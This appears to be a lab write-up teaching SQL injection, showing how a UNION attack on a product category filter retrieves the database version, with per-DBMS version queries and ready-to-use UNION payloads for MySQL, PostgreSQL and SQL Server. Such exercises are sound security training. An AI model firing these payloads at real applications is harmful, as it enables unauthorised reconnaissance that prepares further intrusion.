# SQL Injection: Querying Database Type and Version

## 1. Lab Objective

### Question

This lab contains a SQL injection vulnerability in the product category filter.

You can use a **UNION attack** to retrieve the results of an injected query.

**Goal:** Retrieve and display the database version string.

---

## 2. Understanding the Vulnerability

**Q1. Do databases store information about their own version?**

Yes. Database management systems expose version information through built-in functions, system variables, or system views.

**Q2. Can we retrieve the database version using SQL queries?**

Yes. However, the syntax differs depending on the database management system (DBMS).

### Database version queries

| DBMS | Version query |
|---|---|
| Oracle | `SELECT BANNER FROM v$version;` |
| MySQL | `SELECT VERSION();` |
| PostgreSQL | `SELECT version();` |
| Microsoft SQL Server | `SELECT @@VERSION;` |

These queries are useful for **database fingerprinting**: identifying which database system is running.

Need to find out how many columns are returned to perform SQLi.

---

## 3. Identifying the Database

The application executes a query similar to:

```sql
SELECT name, description
FROM products
WHERE category = 'Food & Drink';
```

**Note:** This is a hypothetical representation.

The injection point is the `category` parameter.

---

## 4. Retrieving the Database Version

### Step 1: Constructing the injection

The original query returns two columns:

```sql
SELECT name, description
FROM products
WHERE category = 'Food & Drink';
```

We need to retrieve the version information while maintaining the same two-column structure.

## Payloads

### MySQL

```sql
' UNION SELECT VERSION(), NULL--
```

### PostgreSQL

```sql
' UNION SELECT version(), NULL--
```

### Microsoft SQL Server

```sql
' UNION SELECT @@VERSION, NULL--
```

**Note:** The UNION examples assume the original query returns two columns and the first column accepts string values.

---

## 6. Key Concepts Learned

| Concept | Purpose |
|---|---|
| DBMS fingerprinting | Identifying the database system |
| Version query | Retrieving database version information |
| `v$version` | Oracle system view |
| `BANNER` | Oracle version information |
| `VERSION()` | MySQL/PostgreSQL version function |
| `@@VERSION` | SQL Server version variable |

### Key Takeaways

- Different DBMSs expose version information through different functions and system views.
- Database fingerprinting helps identify the SQL syntax and features supported by the target DBMS.
- Oracle stores version information in the `v$version` system view.
- A UNION injection must maintain the original query's column count and compatible data types.